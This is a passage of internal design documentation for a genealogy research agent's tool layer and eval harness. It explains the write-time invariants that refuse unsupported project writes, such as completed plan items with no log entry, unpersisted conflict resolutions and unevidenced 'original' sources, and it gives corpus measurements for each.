- **The remedy is a caveat plus an on-demand crawl, not an exact count.**
  Considered and rejected: crawling remote branches inside every reader
  (real engineering cost for speculative value — measured 2026-08-25 at 23
  stale-branch result JSONs against 0 runs behind an open PR, so an
  embedded crawl would add that cost and noise to every invocation for no
  live gain that day), and warning when an open PR touches
  `eval/runlogs/e2e/` (needs network access in a module deliberately kept
  pure-analysis). What shipped instead: `make e2e-branch-only`
  (`eval/harness/scripts/branch_only_runlogs.py`) diffs `git ls-tree` between
  HEAD and every local/remote-tracking ref already known to the checkout, and
  excludes any ref already merged into HEAD — a merged-then-deliberately-deleted
  run is not a run HEAD is missing, only a run HEAD chose to drop; without the
  exclusion, a prior fixture-authoring cleanup that removed two runs from
  `main` on purpose still reported them as branch-only on the long-merged
  ref they were authored on.

  The module itself makes no network call; the Makefile target fetches
  (`--prune`) first, since a branch nobody has locally fetched is invisible
  to it regardless of how in-flight its work is. That is not a theoretical
  gap: the "0 runs behind an open PR" figure above was contradicted by a
  genuinely in-flight graded run within about a day of being measured, and a
  crawl run without fetching first missed it for exactly that reason — the
  tool is weakest precisely where this issue is strongest. Re-measured
  2026-08-27 with the fetch-first fix in place, then cross-checked by hand
  against `gh pr list --state open`: 21 result JSONs across 16 refs, of which
  1 ref is behind a currently-open PR — nonzero, confirming the fix closes
  the gap the counterexample found, and still a small minority, which is why
  the crawl leaves the GitHub-side cross-reference to the human rather than
  querying it itself. A human runs the target and triages the result only
  when a decision is actually about to be taken off one of these counts.
- The **replayed** counts read the whole corpus. The three post-hoc checks: citation-nulling **0** of 159
  scanned, conflict-unpersisted **4 runs** of 159 (10 summaries across 9 of 194 runs when it graduated, measured at 0b65122bc), warnings-unchecked **0 runs**
  of 67 scanned, 134 skipped. The skips are the capture-stripped logs, which
  carry no `response_summary` and so cannot hold the refusal marker; the
  orphan run log (`william-ferber-ancestry`) is no longer among them, because
  the retargeted check needs no baseline tree to diff against. Every replay **names** the runs it
  could not read rather than counting them clean, per check: a denominator that
  quietly shrank reads as a clean corpus, which is the failure this whole section
  exists to correct.

**§8 `same_person` provenance: enforced by the writer, retired from the
harness.** `research_append` refuses a `person_evidence` link to a reachable
record persona unless `same_person` scored that pairing, and refuses a score on a
person minted from the very record the link cites (`personEvidenceScoreInvariants`
and `mintedFromThisRecord` in `research-append.ts`). That refusal binds on every
path, Cowork and hosted included, so the e2e harness no longer checks it: the
post-run detector, the live shadow hook and the opt-in `PERSON_EVIDENCE_GUARD=deny`
mode were deleted at harness v9. Every remaining case they raised was one the
writer allows on purpose, a person minted from the record the link cites; all 24
raised over 2026-10-18..11-01 were that case. Runs logged before v9 still store
the message, and `make e2e-corpus` files it under `same_person (retired at v9)`.

**One class of write genuinely cannot be scored.** The writer narrows on whether a
**record persona is reachable**, not on whether `record_persona_id` is null.
`same_person` never reads `record_persona_id`; that field is a pointer into a
retained search sidecar, so a null value proves only that no sidecar was kept.

**Read the table below as what the predicate assumes, not as what is true.**
`same_person`'s project-relative arm resolves the record itself — retained
sidecar, fresh read, or, failing both, a persona projected from the record's own
extracted assertions — so the bottom three rows are scorable in practice and only
two exemptions survive in the tool: the record holds no persona for the party this
link is about, and the candidate is a stub minted from the very persona being
scored. Until the predicate is widened the table over-exempts, which is the safe
direction.

What `personaReachable` treats as deciding reachability:

| provenance | reachable? | why |
|---|---|---|
| non-null `record_persona_id` | yes | `research_append` verified it against the record's `gedcomx.persons[]` on write |
| `record_read` | yes | returns a `SimplifiedGedcomX` with a persons array — the persona was in hand |
| `record_search` with a retained `results_ref` | yes | the sidecar result carries the record's `gedcomx` |
| `person_record_matches` | yes | an accepted FamilySearch hint (search-hints' record mode): its ark is a `1:1:` record persona, which record-extraction fetches with `record_read` |
| `fulltext_search` | **no** | an FTS result carries transcript text, names and places but no GedcomX, and its ARK is a `3:1:`/`3:2:` image entry `record_read` (which takes a `1:1:` record-persona ARK) cannot open |
| image, external site, PDF | **no** | unstructured; no persons array |
| a search whose sidecar was not retained | **no** | nothing to read the persona out of |
| provenance that cannot be resolved | **required anyway** | unknown is not proof; exempting on an absent field would let an assertion written with no `log_entry_id` shed the requirement |

**The circular case.** Scoring a record persona against a tree person *minted
from that same persona* can only confirm itself, so a null `match_score` is
correct there. The writer detects it from the person's source refs: every record
they reach is the one under scrutiny, and the person is neither a FamilySearch
person nor in the starting tree (`mintedFromThisRecord`).

**The question is "what did the run retain", not "what could be fetched".** The
table reads the provenance lane, which a sidecar on disk or an already-returned
`record_read` document can answer offline. It deliberately does not decide
whether a *fresh* fetch would produce a persona: a `record_id` that is a `1:1:`
FamilySearch record ARK on a sidecar-less search or an `image_transcribe`
assertion stays exempt, because flagging on an unproven capability is the error
corrected in the `fulltext_search` lane above. Tightening it also obliges
`person-evidence` to reach for `record_read` on a sidecar-less search, which
roughly eleven of its unit tests exercise while stocking no `record_read` or
`same_person` fixture.

**A person minted from an earlier record is scorable, and must be scored.**
`same_person` scores document content, not identity resolution. Probed live
(`packages/engine/mcp-server/dev/probe-same-person-local-id.ts`), holding the
record side and every fact constant and varying only the tree side's `ark`:

| arm | tree focus | score |
|---|---|---|
| A | real ARK (control) | `0.999967` |
| B1 | ARK removed, local id `I1` | `0.9999484` |
| B2 | identical to B1, fresh random mint | `0.9999484` |
| C | every tree ARK removed | `0.9999484` |

B1 and B2 are identical although `randomFsId()` mints a different id per call.
The probe is a single pair with strongly agreeing name, date, place and a parent
relationship; a minted person carrying thinner content scores lower, which is a
real weak-match signal, not an ARK artifact.

## 5. Write-boundary invariants

### Not being in a project is a refusal that names the way in

Reverses the earlier ruling that it is fine for standalone work not to be persisted
(replaced by the lead's ruling of 2026-11-19: every activity starts a project). `server.ts` calls `projectGateRefusal` once, beside `rejectUnknownArgs`,
and every tool except `project_create`, `project_list`, `project_context`, `login`,
`logout`, `auth_status` and `tree_gaps` (the tree survey, which writes nothing and runs
with no project in folder mode) returns `isError: true` with `NO_PROJECT_REFUSAL` when
`projectPath` is absent or names a folder that holds no project. The text names both
routes: `project_create` with the researcher's request as the objective and no
`personId` for an activity with no person, or init-project with the FamilySearch
person ID for research on a person. The gate does not create a project: a search
tool never sees the researcher's message, and a folder holds one project.

`classifyProjectPath` still decides the states, independent of any filename. Only
`project` (both files, or exactly one: a broken project, which stays loud in the
tool) passes the gate; absent, a missing directory and a directory with neither file
are refused. A connector store has no directories, so a fresh `/proj_` path with no
`projects` row classifies as no project and is refused until `project_create` runs.
The check of the argument comes first: a connector call that names no project holds a
store that cannot classify. The two connector-only view tools are dispatched before
the gate and resolve their project themselves.

`tests/packaging/project-gate.test.ts` fails when a schema outside the exempt tools lacks
`projectPath` in `required` (the exempt tools excepted), and drives the gate both ways. The harness mirrors it in
`eval/harness/harness/mock_mcp.py` (`NO_PROJECT_REFUSAL`, `PROJECT_EXEMPT_TOOLS`).
A tool called directly on a folder with no project fails with the same words
(`NO_PROJECT_REFUSAL`); only `project_context` still answers `reason: "no_project"`.

### Set-once project fields

`title` and `subject_person_ids` on the `project` singleton may be
written while unset and never rewritten. `objective` was a third until 2026-11-03
(lead ruling 2026-10-29): a website researcher has no file access, so the
route this section used to name for correcting it did not exist. It is now
rewritable through `research_append`, and the plugin hook denies that write to
every subagent (§6, `project.objective`). Empty counts as unset, per type — `""`
for a string, `[]` for a list — because `subject_person_ids` is seeded as an
empty array rather than omitted, so a truthiness test would refuse the first
legitimate write.

Implemented as `initOnlyFields` on the section config in
`packages/engine/mcp-server/src/tools/research-append.ts`. It exists because the
ownership declaration's own statement of the harm is "a skill rewrites the
objective, and every later skill plans against a changed goal it never agreed
to". The two remaining fields are fixed for the life of the project, and the
refusal says so rather than naming a route.

**It constrains the system, not the researcher.** No gate here carries an
override mechanism (ADR-0011, ruling 2026-08-24), and on the desktop none needs
one: the raw-write lockdown binds the agent, never a text editor, so the
researcher's override is the file itself, and preventing a person from editing
their own project is explicitly out of scope for this layer. That route does
not exist on the hosted path, where the project lives in a sandbox — see the
ADR's two stated limits — which is why the refusal no longer names it, and why
`objective`, the one field a researcher routinely needs to correct, left this
gate.

### A logged query names only filters its search sent

`research_log_append` refuses an op whose explicit `query` names a filter key
the staged search never sent (`research-log-editor-spec.md` §8.3, the rule and
its scope; §7, why the tool owns this and not the values). The ground truth is
the staged payload's own echo of the call's arguments, which the caller does not
author, so the rule is decidable from the project documents alone. A
`record_search` nil now sits outside the rule's reach for a different reason:
the tool writes that entry itself, from the arguments it was called with, so
there is no hand-typed claim left to judge — which closes the one gap this rule
could never cover, since a nil stages nothing to check against. It refuses
rather than corrects: overwriting `query` would erase the only evidence of how
often a caller misstates its filters, which an audit trail exists to keep.

It is a preflight, run over every op before any op is applied, so the refusal
comes before any op writes a sidecar. (No refusal consumes a staged handle: the
staged file is removed only after research.json commits.) No override (ADR-0011).

Its limit is the ground truth itself. A nil search stages nothing, and neither
does a search made without a `projectPath`, so neither is judged, and the eval's
`report_*` observers are the only plane that sees them. External-site entries
have no staged echo either, and are observed the same way. The eval mock stages
the call's own arguments for `record_search` and `fulltext_search`, as production
does; before it did, it staged a fixture's recorded query, and every unit-eval
misstatement the observers first reported was an entry filled from one.

### A negative search's rows include a record the tree cites on its subject

`research_log_append` refuses a `record_search` op logged `negative` or `error`
whose staged rows include a record the project tree already cites on the search's own
subject, when that record is what the search was for
(`research-log-editor-spec.md` §8.6, the rule and its four conditions). In the
Phipps feedback session the first row of the 1860 census search was the
census the tree cited on the subject from the start, logged negative because
its indexed surname differed, and the researcher was told the household could
not be found. The ground truth is the project tree and the staged payload's own
echo of the call, raw `subjectId` included, so the rule is decidable from the
project documents alone. It reads the tree, never FamilySearch's
`attachedToSubject`, which the staged sidecar does not carry: it is written before ranking, and ranking is kept out of it by a standing ruling.

It is a preflight, run over every op before any op is applied, on the staged
envelope the staged-ref check already read and the tree already loaded under the
project lock. No override (ADR-0011).

As the issue scoped it, the collection arm matched on `collectionId` alone. Read
against the committed run logs (ADR-0011 limit 2), that refused 13 negative
entries in ciriaco-bardales-spouse, joao-sousa-death and umbelina-azevedo-death,
none of them the Phipps shape and every one a correct negative: a death or
marriage search pinned to a collection that returned the subject's cited record
in another role (as a Father, as an Other on someone else's death) or of another
type (a death record on a marriage search). The collection arm is therefore off
whenever the query sent a birth, death or marriage window, or named a
`recordType` other than census, since a vital-event search pinned to a mixed
collection is for that event whatever years it sent.

Measured on 2026-11-23 over the run logs at `3d229d815` by `npx tsx
dev/measure-cited-record-negatives.ts --list` (from `packages/engine/mcp-server`),
which judges each op on the sanitized tree as the tool does: of 1,458 negative or
error staged `record_search` ops in the committed unit and e2e run logs, 879 pair
with the search that staged them (614 of those only on a truncated summary's
first rows). A cited subject record appears in the rows of 0 unit ops and of 12
(starting tree) to 14 (final tree) e2e ops, and the rule refuses none of them.
Its control line finds 46 searches of any outcome whose rows include a record
the tree cites on their subject, so the 0 is not a matcher that sees nothing.

Its limits: a record attached in Family Tree but not cited in the project tree is
out of reach; a nil stages nothing and is never judged; and the measurement sees
only the page a run log kept, the first rows of a truncated e2e summary, and the
tree as it stood at the start and end of a run, not at the log call. The Phipps
session itself came from a feedback bundle and is not in the committed corpus,
so the refusal rests on the unit tests and the search-records eval test that
replays it.

### A resolve names how it was settled

`research_append` refuses a conflict write that lands `resolved` — an append, or
an update touching its status, kind, winner, value or rationale — unless
`resolution_kind` says how it was settled and the write carries what that kind
requires (`research-append-tool-spec.md` §5). `competitor`: the winning
assertion, one of `competing_assertion_ids`. `tree`: the tree's existing
conclusion stands; nothing more. `synthesis`: a `resolved_value` no single
assertion states, and a rationale citing at least two distinct `src_`/`a_` ids.

Before it, a resolve could name no winner and say nothing about why. The
conflict-resolution body already said a resolved conflict always names a winner,
and that rule was prose; a genealogist's reading of the eleven committed
winnerless resolves then showed the winner is often not a competing assertion at
all — the tree's value, or a value built from several records — so requiring a
winner outright would have been a false deny on seven of them. The kind is what
lets the rule refuse only a resolve that says nothing. `synthesis` is not free:
it owes the records it was built from, or it would be the label an agent reaches
for to dodge naming a winner.

Scoped like the place-containment rule on the same section, so a conflict
resolved before the rule existed can still take an unrelated edit. No override
(ADR-0011, 2026-08-24). What it cannot see: whether the kind named is the right
one — a `tree` claim is taken at its word, since which value the tree held is not
recorded on the conflict. The eval validator in `test_conflict_resolution.py`
applies the same per-kind requirements to a run's final state.

### A resolution in prose must reach `conflicts[]`

`research_append` refuses a `proof_summaries` write when the summary's question
carries a `search_stop.stop_criteria.conflict_resolution` that claims
a conflict was resolved, and `conflicts[]` holds no record of it
(`research-append-tool-spec.md` §5). Every other conflict gate reads
`conflicts[]` — the completion gate, the conflicted-source rule, the resolve
preconditions — and each passes vacuously when the array is empty, so an
unrecorded conflict was invisible to all of them. That is how an alpha tester's
project reached `completed` with the viewer's Conflicts section reading "No
conflicts recorded" while the resolution sat in prose.

It is the first guard graduated under ADR-0011's labelled-case rule. The harness
detector `find_unpersisted_conflict_resolutions` and the writer precondition
`unpersistedConflictResolutionInvariants` replay one case file, and the
harness detector stays: it reads documents the writer never saw.

Three choices, each decided before it was built. **The write gated is the
summary, not `project.status = "completed"`**: the summary is where every firing
run makes the claim, and the completion transition misses a run that never
completes and refuses where the agent no longer holds the context. **It is not
tier-gated**: most corpus violations stand at `probable` or `possible`, so a
`proved`-only gate would reach almost none. **It asks whether the conflict was
persisted, not whether it was resolved**: `proof-conclusion` is told to write a
`not_proved` summary while a conflict is recorded but open, and refusing that
would block a prescribed step; an open conflict under a tier it forbids is the
conflicted-source rule's and the completion gate's to refuse.

The refusal names the question, quotes the stop-criterion and sends the agent to
conflict-resolution, the only writer of `conflicts[]`. It never suggests
rewording the stop-criterion, because that is how the heuristic is silenced.

### Plan-phase gate on `tree_forget`

`tree_forget` refuses when `research.json` holds any `plans[]` entry. The
forget-and-rederive workflow is a project-start exercise; once a plan exists the
project has moved past setup and forgetting would discard structure the plan was
built against.

The condition is **any entry at all** — not narrowed to active or in_progress.
The narrower reading was rejected (2026-08-31 ruling): it rebuilds the
section-1a framing, and every test written alongside the narrower rule passes,
so nothing catches the difference.

Implemented as a `TreeForgetError` thrown after the project-file reads and
before the dry-run exit, in
`packages/engine/mcp-server/src/tools/tree-forget.ts`.

**Corpus figure.** `grep -rl '"tool": "mcp__genealogy__tree_forget"' eval/runlogs/`
returns no files (measured 2026-09-15) — no committed run has ever called this
tool, so the refusal cannot regress a graded run.

### A terminal plan takes no new items

`research_append` refuses a `plan_items` **append** whose parent plan is
`completed` or `superseded`. A retired plan is a settled audit trail, and the
observed corruption was nine item ops carrying a hard-coded `pl_001` — a
completed plan belonging to a different question — appending themselves to it.

`research-plan/SKILL.md` forbade this in two places and the prose did not bind.
The plan carries `status`, so the question is decidable from the project
documents alone, which is ADR-0011's first test for moving a rule out of prose
and into a writer precondition.

**Appends only, never updates.** `research-plan` supersedes a plan by flipping
`plans.status` alone — its items keep whatever status they held — so an update
is the only route left for moving an item that was stranded in a plan since
retired. Denying it would make that item permanently unreachable, the
unrecoverable false deny ADR-0011's first limit exists to prevent.

**The parent is read live, not from a pre-call snapshot.** ADR-0011's
snapshot-or-live rule turns on whose step the precondition is: a plan created —
or flipped terminal — earlier in the same batch is the same author's own prior
step, and ops apply in order over the mutated in-memory document. A snapshot
read additionally cannot see a same-call plan at all.

**The terminal set is derived, not hand-listed.** It is every `plan_status`
value but `active`, read from `VALIDATOR_ENUMS`, so a value added to the enum is
terminal the moment it exists rather than silently escaping the deny. A
hand-written pair is the stale copy `tests/packaging/tool-schema-enums.test.ts`
refuses, and that check caught exactly this during implementation.

Implemented in the nested-section branch of `applyOne`, in
`packages/engine/mcp-server/src/tools/research-append.ts`, immediately after the
parent is resolved.

**It preempts the misrouted-items refusal** (§4): that arm is a post-pass over
the applied ops, and this throws, so the batch returns before it runs. The
prescription naming the plan the call created therefore moved into this
refusal's message. Two consequences are recorded rather than left to be
discovered: the misroute arm now reaches only an `active` other plan or a
same-call sibling, and its same-question branch survives only where the created
plan is itself terminal — `planActiveInvariants` returns early on a non-active
entry, so the one-active-plan rule does not exclude that case.

**Corpus figure.** **54 of 2447** `plan_items` append ops name a `completed`
parent — 6 calls across 4 run logs — and **0** name a `superseded` parent;
**0** `plan_items` update ops name a terminal parent, measured at a85d8f569.
Per ADR-0011 limit 2 the bar is inspection rather than a rate: every one of the
54 is the same true positive, scenario `flynn-first-plan-surveyed`, `pl_001`,
completed, attached to `q_002`, in `ut_research_plan_005` and
`ut_research_plan_014`. None is a legitimate write, so nothing was escalated.
The figure is a **floor** for the reason the misroute row gives: a plan created
during a run is `active` at creation, so only a seeded scenario fixture can
present a terminal parent. Traversal: `plan_items` ops in the `args` of each
`tool_calls[]` entry over tracked files under `eval/runlogs/` excluding
`.ann.json`, joined to `eval/fixtures/scenarios/<scenario>/research.json` for
the parent's status. Re-derive before quoting.

**What nothing checks.** No check observes whether the refusal message actually
breaks the model's retry loop — the same gap the misroute arm's row records, and
one only a paid eval run could close. Every figure above describes the eval
corpus, not production (`docs/architecture.md` §9.4 gap 3).

### A plan should reach its question's date window

**Rule.** After a write that can change a question's plan coverage — a `plans`
append, a `plans` update carrying `items`, a `plan_items` append, or a
`plan_items` update setting `date_range`, `record_type`, `jurisdiction` or
`status: "skipped"` — `research_append`
takes the span of that question's live plan items (earliest `date_range` start to
latest end; items on a `superseded` plan and `skipped` items left out) and
compares it with the question's `date_window`. When more than half the window's
years fall outside the span, the success payload carries a warning naming the
window, the span and the uncovered count. Judged once per question on the call's
end state. Status-only updates (`in_progress`, `completed`) are not judged, so a
search agent is not re-warned on every item it works. Implemented as
`planWindowFlag` in `packages/engine/mcp-server/src/utils/plan-item-plausibility.ts`.

**Census years.** When those live items include a US federal census item (a
`census` `record_type` that is not a state census, whose `jurisdiction` the census
table's place reading puts in the United States), the same warning also names each
US federal census year inside the window that no US federal census item's
`date_range` covers ("no item covers 1920, 1930"), with or without the span
warning. A `skipped` census item covers its years here, because its `skip_reason`
states why that census cannot hold the record. So does a `completed` US federal census
item on another question's live plan, when it searched a state one of this question's
census items searches: that census was already searched, and without it a parentage
question following a census-placement question was told to plan the census its sibling
had searched. States are compared, not counties, because the agent writes one county
several ways. A plan names no person, so a same-state search for someone else still
counts. That reading applies to the census years only; the span
warning still reads the question's own items. It never names 1890 (almost every
schedule burned) or a year after 1950 (not yet released). Pinned in
`tests/tools/plan-item-plausibility.test.ts`. Advisory like the span warning.

**Why the window lives on the question.** The rule was first scoped on the belief
that a question carries a birth estimate and a death date; it carries neither, and
the failure cited for the one-endpoint case (`anders-monsen-ancestry`) has a death
date in its starting tree. The subject's lifetime is not a stand-in: a rule warning when a question's
plans leave more than 15 years of the subject's adult life (birth + 15 to death)
uncovered fires on **145 of 391** plan-bearing questions across 332 committed
projects (scenario fixtures and e2e final states), measured at 08d5021a6 by
`eval/harness/scripts/measure_question_window_lifetime.py . 15 15` — including the
correct `anders-unna-marriage` plan (1770–1800), death-only plans and parentage
plans. A question's window depends on what it asks, so question-selection states it
(`questions[].date_window`, `research-schema-spec.md` §5.2).

**Decided 2026-10-01 (review-ready), kept.** Advise, never refuse, in every
case. The place half — the item's place against the subject's tree places — is dropped: a string comparison against the
tree's places would fire on every migration.

**The threshold.** More than half: on a 20-year window, 10 uncovered years is
silent and 11 warns (pinned in `tests/tools/plan-item-plausibility.test.ts`). The
span, not summed item years, is what counts, so a census plan of single years
1850…1900 covers a 1845–1908 window.

**What it does not see.** A question without `date_window` — every question
written before the field existed — is never judged. A `questions` update that adds
or changes `date_window` on a question that already has plans is not judged; only
plan writes are. Promoting the warning to a refusal needs the ADR-0011 limit-2
inspection over real windowed plans, which do not exist yet; the first come from
question-selection's eval run.

### `original` needs stored evidence

**Rule.** `research_append` refuses a call whose end state leaves a source
`source_classification: "original"` without stored evidence that the record itself
was examined: a non-empty `transcription`, a non-empty `image_filename`, or a
FamilySearch document-image ARK (`3:1:` or `3:2:`, the one spelling in
`utils/ark.ts`) in `url`. It fires on a source that becomes `original` in the call,
and on an `original` that had evidence and loses it. A `1:1` ARK is an index entry,
someone else's transcription, so it never qualifies, and there is no free-text
escape. Lead ruling 2026-09-02.

**Who it binds.** Every writer, judged on the documents and the call's own ops
(ADR-0011). One batch shape is exempt: at least one assertion append, every one
`record_role: "absent"`. That is `extraction_append`'s absence browse, which may
write `original` for a page-by-page image browse with no stored image
(genealogist ruling 2026-09-30). A caller cannot produce it, because
`researchAppendFromCaller` refuses assertion appends.

**What it does not count, and why.** `image_ark` is not evidence: it postdates the
ruling (it was added 2026-11-05) and the extractor stamps it on every index read whose GedcomX names
a page, while `waitingPages` reads it without a transcription as a page not yet
read. An `original` that never had evidence, written before the rule, stays
writable, so old projects are not locked.

**Narrowings of the 2026-09-02 text, chosen on the facts of 2026-11-12.**
- The upload half (store uploads and set `image_filename` so they can qualify) is
  not built: the 2026-09-30 document-path ruling makes every document `derivative`
  or `authored` ("Nothing on this path is `original`",
  `research-append-tool-spec.md`), so storage to qualify an upload would enable
  what the later ruling forbids.
- `3:2:` counts as well as `3:1:`, because `ark.ts` defines both as document images.
- The absence browse is exempt, as above.

**Cost, measured.** The ruling accepted demoting about 199 of 232 `original`
sources. Since 2026-10-16 the extractor writes `derivative` for every index read;
across the 31 e2e runs from 2026-10-17 to 2026-11-12 there are 0 `original`
sources in 152, so the gate refuses nothing in that corpus. It binds the upgrade
the extractor's own comment names: a later, evidenced edit after reading the page.

### A completed plan item needs a log entry naming it

`research_append` refuses a `plan_items` op that leaves the item at
`status: "completed"` when no `log[]` entry carries its id in `plan_item_id`.
Completing an item asserts the search it names was done; `log[]` is where a
search is recorded. An item completed with nothing attributed to it claims work
no part of the project documents evidences.

Both halves — `plan_items[].status` and `log[].plan_item_id` — live in
`research.json`, so the question is decidable from the documents alone, which is
the first test for moving a rule out of prose and into a writer precondition.
**No skill body states the rule**, and that used to be the argument for leaving
the analogous eval check report-only. The 2026-09-22 ruling reversed that
reading: the satisfying call shape is already documented in the three bodies
that instruct the completed write — `search-full-text/SKILL.md` and
`agents/search-images.md` both show a literal `planItemId: "pli_NNN"`, and
`search-external-sites/SKILL.md` shows the template `"<pli_XXX or null>"` — so
meeting the satisfiability limit did not imply a prose edit or a paid run.
(`search-records/SKILL.md` names the parameter in prose but misroutes the
completed write elsewhere, so it is not counted among the three.)

**Gated on the op that sets the status.** `append` always sets it; `update` only
when `fields` names it. An unrelated edit to an item legitimately completed in
an earlier call is untouched, and `in_progress` and `skipped` moves are never
refused — the same forward-direction discipline the `questions` and
`hypotheses` arms carry.

**An append carrying `completed` is refused unconditionally.** The id is
assigned inside the call, so no log entry can already name it. That is the same
defect in a different shape, not a false deny.

**Read live, and the choice is provably free.** `log` is not a `research_append`
section — it is absent from `SECTIONS`, and the ownership table gives it to
`research_log_append` alone, which is append-only — so no op in a batch can
change `log[]`, and the live document and the pre-call snapshot carry an
identical `log`. This is measured rather than argued: swapping the read to the
snapshot is behaviour-preserving across the whole unit suite. Live is what the
snapshot-or-live rule asks for anyway, since `research_log_append` persists
before `research_append` is called in every satisfying corpus run.

**The refusal names a move the agent can make.** `research_log_append` has no
update op — every op allocates the next log id — so an entry already written
with `planItemId: null` cannot be re-attributed, and "fix the log entry" would
be an instruction the agent cannot follow. The message therefore prescribes an
append, and says which of the two legitimate shapes was got wrong, because
`planItemId: null` is itself documented for an ad-hoc browse. Where the search
was *already* logged unattributed, the settled remedy is to leave the item
`in_progress`: re-logging writes a durable duplicate that every reader of
`log[]` counts twice, and `skipped` states the search was not done, which is
false. An open item misstates nothing. A refused **append** gets its own remedy:
its id is assigned inside the call, so the item cannot be logged first, and
`in_progress` is the one status that blocks the exhaustive declaration — while
`planned` would have `search-records` repeat the search. So the message says not
to add an item for a search already done, and to cite that search's log id in the
question's `search_stop.log_entry_ids` instead. An update re-sending
`completed` on an item already completed before the call is not refused.

**The same check runs on the `plans` section.** Scoping it to `plan_items` ops
alone would leave a documented route around it: the `plans` append branch
spreads the caller's entry wholesale and the `plans` update branch copies
arbitrary keys, so `entry.items` and `fields: { items: [...] }` both reach
`items[]` with no `plan_items` op existing. §5's `plans` append row names inline
non-empty `items` as one of two satisfying shapes "both already in use", so this
is a documented call shape, not a corner. The arm changes no corpus outcome, measured at 4791ea9cb:
8 of 376 `plans` append ops carry non-empty inline `items`. Six carry only
`planned` items; the other 2, both in one `research` unit run (`ut_research_002`),
carry a `completed` item on calls already refused for other reasons — an
unresolved `pl_PLACEHOLDER`, then schema errors. No `plans` update writes `items`.

Implemented as `planItemLogAttributionInvariants` in the invariant-dispatch
block of `applyOne`, in
`packages/engine/mcp-server/src/tools/research-append.ts` — a content invariant
over the whole document, not a structural deny in the nested-section branch
where the terminal-plan rule above sits.

**Corpus figure.** The rule fires on **1 of 24** `plan_items` update ops that
set `completed` in the unit corpus, measured at 4791ea9cb, and on the one unit
append that sets `completed`. The update refusal is a true positive:
`search-images`, scenario `mid-research-flynn`, which wrote two log entries from
an `image_search` with `plan_item_id: null` and then marked the item completed,
with every validator passing. The append is the case the append remedy exists
for: `research`, `ut_research_002`, builds a plan for `q_003` after the fact and
marks its first item completed because that search was already logged, as
`log_005`, under `q_001`. The bar here is inspection rather than a rate.

**The e2e plane is not clear, and the card that scoped this work did not measure
it.** Measured at 4791ea9cb: **32 of 1254** `plan_items` update ops are refused
there, plus all 4 `completed`-setting appends — **36 of 1258**, over 17 run logs
across 15 scenario fixtures. Each is the same defect in shape, so none is a
false positive, but the production cost is an order of magnitude above the unit
figure and is stated here so a reader does not take the unit number for the
whole story.

**Replay the traversal in call order; the ordering is load-bearing.** The rule
reads live state, so only a log entry written in an EARLIER call satisfies it.
An order-blind join — asking whether the run appended a naming entry at any
point — gives 28 of 1254 (32 of 1258, 15 run logs, 13 fixtures) and is a floor,
not the rate. The 4 it misses are the ones a reviewer should look at hardest,
because in each the agent *did* log the search, one call too late:
`bagley-father-1884` completes `pli_005` at calls 131 and 132 and appends the
naming entry at call 133; `young-marriage-1828` completes `pli_008` at call 109
and logs it at 110, and `pli_009` likewise. Those runs pay a retry rather than
being caught in a fabrication, which is the false-deny budget this row exists
to state.

**Populations.** The two figures above are the unit and e2e planes.
`eval/runlogs/_2491-exploratory-quarantine/` is counted in neither: it holds 58
`plan_items` update ops setting `completed`, 1 of them refused. The `plans`
denominator above (376) spans all three planes, so the two are not directly
reconcilable — said here rather than left for whoever re-derives.

Traversal: `plan_items` and `plans` ops in the `args` of each `tool_calls[]`
entry — both the batched `ops` form and the single-op form — over tracked files
under `eval/runlogs/` excluding `.ann.json`, walked in the order the run's own
`tool_calls[]` records them, joined to
`eval/fixtures/scenarios/<scenario>/research.json` for the seeded
`log[].plan_item_id` set and to the `research_log_append` calls that PRECEDE
each op for the ones the run added. Re-derive before quoting.

**The eval validator is the complement, not the mirror.**
`test_no_plan_item_status_written_when_no_entry_names_one` in
`eval/harness/validators/test_search_external_sites.py` was promoted from
`report_` to `test_` by the same ruling. Its predicate is deliberately different
on both axes and must not be rewritten to match the tool's: it skips as soon as
any new log entry names any plan item (coarser on attribution) and then refuses
any status change (broader on status). That reach is the point — it covers
`in_progress` and `skipped` moves, which the tool rule never refuses — in
`search-external-sites`, whose 2 `completed` writes both log `planItemId` first,
the tool rule refuses nothing.
Nothing its 5 committed run logs hold can show whether it ever fired: `as_dicts`
(`validator_runner.py`) drops every `report_*` result from the run log, fired or
not, and a fired one reaches only the judge, as an unnamed observation.

**What nothing checks.** Two things. No check observes whether the refusal
message breaks the model's retry loop — the gap every row in this section
records. And nothing observes the interaction with the exhaustiveness gate: an
item left `in_progress` under the settled remedy blocks
a stop-gate `search_stop.stopped_because` on its question's active plan, so a run that
tries to complete an EXISTING item whose search was already logged with
`planItemId: null` has no route to declare that question exhaustive. The append
form no longer reaches that dead end, since its remedy cites the log id instead. The escape is the message's first clause — log the search
with `planItemId` — which is available whenever the search was not already
logged unattributed. Only a paid eval run could show how often the narrow case
is reached.

### A completed plan item needs a search that could have found something

A plan item may not stand at `completed` when every full-text search attributed
to it was **guaranteed to return nothing**: scoped to image groups FamilySearch
does not report as full-text searchable. Such a nil is a fact about the volume's
coverage, not about the person, so the completion claims a search that could not
have happened — and nothing downstream then knows the volume is unread, so
`research-exhaustiveness` and the proof's "Not yet reached" list both omit it
The case that prompted the rule was a Walpole,
New Hampshire town-records item closed `completed` while its own log recorded
the volume as not full-text searchable, leaving baptisms the researcher later
named out of the proof's unreached list. One of its five attributed full-text
searches named an image group, returned nothing, and named an id FamilySearch
does not report as searchable; the other four were keyword or place searches
returning thousands of rows that searched no volume. This rule refuses that
completion — verified against the bundle's own documents with the live answer on
2026-11-13, and through the unknown-id hole above, since the id is a collection
rather than an image group.

Refused only when all four hold: the item's attributed non-`error` entries
include a `fulltext_search` scoped to a `query.imageGroupNumber`; every such
entry is void (`results_available === 0`); every such id is a bare run of digits
and FamilySearch reports none of them as searchable; and no `image_search` entry,
at any outcome including `error`, names the item. The fourth keeps the rule clear
of the pattern the lead dropped on 2026-11-09 — an index item closed after every
page returned 403, and two capped partial browses also marked completed.

`planItemSearchedSkipInvariants` is silent wherever this rule would refuse, so a
skip remains the item's exit. Without that exemption the item would be neither
completable nor skippable and its question never declarable, the deadlock the
dispose flow removed.

Unlike every other write-boundary invariant here, this one needs an answer the
documents do not hold, so `researchAppendFromCaller` resolves it once per call
from an ops-gated unlocked pre-read and threads it in. Everything that cannot
answer — a failed request, a spent FamilySearch budget, a read past its time
budget, no loader at all — is UNKNOWN, and UNKNOWN never refuses.

The answer carries **the ids that were asked about** alongside the ids reported
searchable, and the rule refuses only when it holds an answer for every id it is
judging. That is what makes the unlocked pre-read safe, and the first statement
of this was wrong in the dangerous direction: an id missing from the pre-read is
missing from the request and therefore missing from the reply, which is exactly
what would make the "none of them are searchable" condition hold. A document
